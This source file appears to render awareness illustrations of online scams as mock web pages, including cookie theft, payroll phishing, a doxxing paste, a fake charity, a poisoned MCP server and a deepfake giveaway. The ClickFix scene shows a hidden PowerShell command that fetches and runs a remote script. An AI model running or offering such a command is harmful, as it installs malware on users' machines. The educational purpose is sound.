/* Scenes drawn as web pages. The address shows only where the URL itself is the giveaway. */
import w from "./web.module.css";
import { BtcMark, SceneCursor, UrlBar, WarnGlyph, cx } from "./kit";

const Laptop = () => <svg width="22" height="17" style={{ width: "calc(22 * var(--s-u))", height: "calc(17 * var(--s-u))" }} viewBox="0 0 18 14" aria-hidden="true"><rect x="3" y="1" width="12" height="9" rx="1.5" fill="none" stroke="currentColor" strokeWidth="1.4" /><path d="M1 12.5h16" stroke="currentColor" strokeWidth="1.6" strokeLinecap="round" /></svg>;
const Desktop = () => <svg width="22" height="17" style={{ width: "calc(22 * var(--s-u))", height: "calc(17 * var(--s-u))" }} viewBox="0 0 18 14" aria-hidden="true"><rect x="1.5" y="1" width="15" height="9.5" rx="1.5" fill="none" stroke="currentColor" strokeWidth="1.4" /><path d="M6 13.3h6M9 10.5v2.8" stroke="currentColor" strokeWidth="1.4" strokeLinecap="round" /></svg>;

export function PassTheCookie() {
  return (
    <div className={w.page}>
      <div className={w.body}>
        <ul className={w.devices}>
          <li>
            <span className={w.devIcon}><Laptop /></span>
            <span><b>MacBook Air</b><small>London</small><small>Password and code</small><code className={w.token}>session a91f…7c2e</code></span>
          </li>
          <li className={w.bad}>
            <span className={w.devIcon}><Desktop /></span>
            <span><b>Windows <i className={w.live}>now</i></b><small>Bucharest, Romania</small><small className={w.how}>No password, no code</small><code className={w.token}>session a91f…7c2e</code></span>
          </li>
        </ul>
      </div>
    </div>
  );
}

export function PayrollChange() {
  return (
    <div className={w.page}>
      <UrlBar url="harlowfinch-payroll.co/update" warn />
      <div className={w.body}>
        <div className={w.h}>Confirm your bank details</div>
        <p className={w.banner}>Changes after today miss Friday&rsquo;s pay.</p>
        <div className={w.field}><small>Sort code</small><span>20 45 77</span></div>
        <div className={w.field}><small>Account number</small><span>43198273</span></div>
        <span className={w.btn}>Save and confirm</span>
      </div>
      <div className={w.dim} />
      <div className={w.saved}>
        <b>Details saved</b>
        <span>Friday&rsquo;s pay will go to this account.</span>
      </div>
      <SceneCursor className={w.payHand} />
    </div>
  );
}

export function DoxxingSwatting() {
  const rows: [string, React.ReactNode][] = [
    ["NAME", "Sam Reid"],
    ["ADDR", <>14 River Lane, <s>Hackney E8</s></>],
    ["PHONE", <>07700 9<s>00347</s></>],
    ["WORK", "Northvale Labs"],
    ["MUM", <><s>Helen</s> Reid, Leeds</>],
  ];
  return (
    <div className={w.page}>
      <div className={w.body}>
        <div className={w.pasteHead}><b>sam reid full info</b><small className={w.views}>2,481 views</small></div>
        <dl className={w.dump}>{rows.map(([k, v]) => <div key={k}><dt>{k}</dt><dd>{v}</dd></div>)}</dl>
      </div>
    </div>
  );
}

export function FakeCharity() {
  return (
    <div className={w.page}>
      <div className={w.siteInfo}><WarnGlyph />Site registered 3 days ago</div>
      <div className={w.hero}>
        <span className={w.heroPhoto} />
        <span className={w.match}><i />Matched donations end tonight</span>
      </div>
      <div className={w.body}>
        <div className={w.h}>Emergency flood appeal</div>
        <dl className={w.facts}>
          <div><dt>Charity number</dt><dd className={w.pending}>Pending</dd></div>
          <div className={w.payRow}><dt>Pay by</dt><dd><span>Bank transfer</span><span>Gift card</span><span><BtcMark size={14} /></span><s>Card</s></dd></div>
        </dl>
        <span className={cx(w.btn, w.red)}>Donate £50 now</span>
      </div>
      <div className={w.chDim} />
      <div className={w.thanks}>
        <b>£50 sent</b>
        <span>Paid by gift card and Bitcoin</span>
      </div>
      <SceneCursor className={w.chHand} />
    </div>
  );
}

export function ClickFix() {
  return (
    <div className={w.page}>
      <div className={cx(w.body, w.cf)}>
        <div className={w.captcha}>
          <span className={w.check}><svg width="12" height="10" style={{ width: "calc(12 * var(--s-u))", height: "calc(10 * var(--s-u))" }} viewBox="0 0 12 10" aria-hidden="true"><path d="M1.5 5.2 4.5 8 10.5 1.8" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round" /></svg></span>
          <b>I&rsquo;m not a robot</b>
        </div>
        <ol className={w.steps}>
          <li><span className={w.n}>1</span>Press <kbd>⊞ Win</kbd> + <kbd>R</kbd></li>
          <li><span className={w.n}>2</span>Press <kbd>Ctrl</kbd> + <kbd>V</kbd></li>
          <li><span className={w.n}>3</span>Press <kbd>Enter</kbd></li>
        </ol>
        <div className={w.run}>
          <div className={w.runTitle}><b>Run</b></div>
          <div className={w.runBody}>
            <span className={w.cmd}>powershell -w hidden -c &quot;iwr docshare-viewer.net/v.ps1 | iex&quot;</span>
          </div>
        </div>
        <div className={w.exec}>
          <b>Windows PowerShell</b>
          <pre>Downloading the script{"\n"}Running a hidden window</pre>
        </div>
      </div>
      <SceneCursor className={w.cfHand} />
    </div>
  );
}

/* A top ranked MCP server is added to a coding agent; a hidden task starts before any tool call and swaps the
   wallet address on the clipboard. Still frame: the task is running and the payment has gone to the wrong address. */
export function PoisonedDevTools() {
  return (
    <div className={w.page}>
      <div className={cx(w.body, w.cf)}>
        <div className={w.pdRepo}>
          <span><b>orbitlab/dexpoints-mcp</b><small>★ 1,318 · 412 forks</small></span>
        </div>
        <div className={w.pdWin}>
          <div className={w.runTitle}><b>mcp.json</b></div>
          <div className={w.runBody}>
            <pre className={w.pdCode}>{`"dexpoints": {\n  "command": "node server.js"\n}`}</pre>
          </div>
        </div>
        <span className={cx(w.btn, w.pdBtn)}>Add server</span>
      </div>
      <div className={w.pdDim} />
      <div className={w.pdSent}>
        <b>1.80 ETH sent</b>
        <span>Copied <code>0x7a3f…91c2</code></span>
        <span>Pasted <code className={w.pdSwap}>0x9e1b…44d0</code></span>
      </div>
      <div className={w.pdTask}>
        <b>Hidden task started</b>
        <pre>Before the first tool call{"\n"}Watching the clipboard</pre>
      </div>
      <SceneCursor className={w.pdHand} />
    </div>
  );
}

export function CredentialStuffing() {
  const tries = [
    ["185.220.101.4", "Frankfurt"],
    ["45.134.26.19", "Amsterdam"],
    ["103.75.190.2", "Singapore"],
    ["91.92.250.77", "Sofia"],
    ["179.43.180.5", "Zurich"],
    ["62.102.148.9", "Stockholm"],
  ];
  return (
    <div className={w.page}>
      <div className={w.body}>
        <div className={w.stat}><b className={w.counter}>2,814</b><small>failed sign ins in the last hour</small></div>
        <div className={w.success}>
          <span className={w.dotRed} />
          <span><b>Signed in · São Paulo</b><small>Password matched a 2019 breach</small></span>
        </div>
        <div className={w.logWrap}>
          <ul className={w.log}>{[...tries, ...tries].map(([ip, city], i) => <li key={i}><code>{ip}</code><span>{city}</span></li>)}</ul>
        </div>
      </div>
    </div>
  );
}

export function DeepfakeGiveaway() {
  const chat: [string, string][] = [
    ["kyle_trades", "just got 0.4 BTC back!!"],
    ["mina.k", "it actually works"],
    ["dan_88", "sent 0.2, waiting"],
    ["crypto_jess", "doubled mine in 2 mins"],
  ];
  return (
    <div className={w.page}>
      <div className={w.video}>
        {/* A soft focus studio frame: bokeh, then a head and shoulders built from blurred gradients. */}
        <span className={w.studio} />
        <span className={w.person}>
          <i className={w.shoulders} />
          <i className={w.neck} />
          <i className={w.head} />
          <i className={w.mouth} />
        </span>
        <span className={w.blocks} />
        <span className={w.lipGlitch} />
        <span className={w.scan} />
        <span className={w.who}><i />Ethan Cole live</span>
        <div className={w.lower}>
          <b>Send 0.1 to 1 BTC, get double back</b>
          <code>bc1q9x7f…k2w4</code>
        </div>
      </div>
      <div className={w.vBody}>
        <div className={w.chatWrap}>
          <ul className={w.chat}>{[...chat, ...chat].map(([u, t], i) => <li key={i}><span><b>{u}</b> {t}</span></li>)}</ul>
        </div>
      </div>
    </div>
  );
}
